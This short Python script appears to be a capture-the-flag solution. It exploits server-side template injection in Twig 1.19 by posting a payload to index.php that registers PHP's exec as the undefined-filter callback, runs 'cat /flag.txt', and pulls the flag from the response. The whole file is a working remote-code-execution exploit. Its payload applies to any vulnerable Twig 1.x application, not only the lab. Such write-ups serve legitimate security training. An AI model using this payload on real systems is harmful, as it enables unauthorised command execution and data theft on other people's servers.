# Twig 1.19 SSTI: register exec as the undefined-filter callback (single quotes survive htmlspecialchars on PHP 8.0)
import sys, re, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
p = "{{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('cat /flag.txt')}}"
body = urllib.request.urlopen(base + '/index.php', urllib.parse.urlencode({'name': p}).encode()).read().decode()
m = re.search(r'FLAG\{[^}]+\}', body)
if not m: sys.exit('no flag: ' + body[:300])
print(m.group(0))
